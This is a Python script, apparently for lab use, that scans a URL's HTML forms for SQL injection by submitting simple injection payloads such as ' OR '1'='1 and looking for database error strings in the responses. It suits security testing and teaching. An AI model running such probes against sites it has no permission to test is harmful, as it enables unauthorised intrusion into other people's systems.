import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin
import logging

# Configure logging
logging.basicConfig(
    filename="scan_report.txt",
    level=logging.INFO,
    format="%(asctime)s - %(message)s"
)

session = requests.Session()
session.headers["User-Agent"] = "SQLScannerLab/1.0"

SQL_ERRORS = {
    "you have an error in your sql syntax",
    "warning: mysql",
    "unclosed quotation mark",
    "quoted string not properly terminated",
    "sql syntax",
    "mysql_fetch",
    "syntax error"
}

PAYLOADS = ["'", "\"", "' OR '1'='1"]

def get_forms(url):
    response = session.get(url)
    soup = BeautifulSoup(response.content, "html.parser")
    return soup.find_all("form")

def get_form_details(form):
    details = {}
    details["action"] = form.attrs.get("action")
    details["method"] = form.attrs.get("method", "get").lower()
    details["inputs"] = []

    for input_tag in form.find_all("input"):
        input_type = input_tag.attrs.get("type", "text")
        input_name = input_tag.attrs.get("name")
        input_value = input_tag.attrs.get("value", "")

        if input_name:
            details["inputs"].append({
                "type": input_type,
                "name": input_name,
                "value": input_value,
            })

    return details

def is_vulnerable(response):
    content = response.text.lower()
    for error in SQL_ERRORS:
        if error in content:
            return True
    return False

def scan_sql_injection(url):
    print(f"\n[+] Scanning {url}")
    forms = get_forms(url)
    print(f"[+] Detected {len(forms)} forms.")

    for form in forms:
        details = get_form_details(form)
        action = details["action"]
        target_url = urljoin(url, action)

        for payload in PAYLOADS:
            data = {}

            for input_tag in details["inputs"]:
                if input_tag["type"] == "submit":
                    continue

                if input_tag["value"]:
                    data[input_tag["name"]] = input_tag["value"] + payload
                else:
                    data[input_tag["name"]] = f"test{payload}"

            if details["method"] == "post":
                response = session.post(target_url, data=data)
            else:
                response = session.get(target_url, params=data)

            if is_vulnerable(response):
                print(f"[!!!] SQL Injection vulnerability detected at: {target_url}")
                logging.info(f"VULNERABLE: {target_url}")
                return

    print("[-] No SQL Injection vulnerability detected.")
    logging.info(f"SAFE: {url}")

if __name__ == "__main__":
    target_url = input("Enter LAB test URL: ")
    scan_sql_injection(target_url)
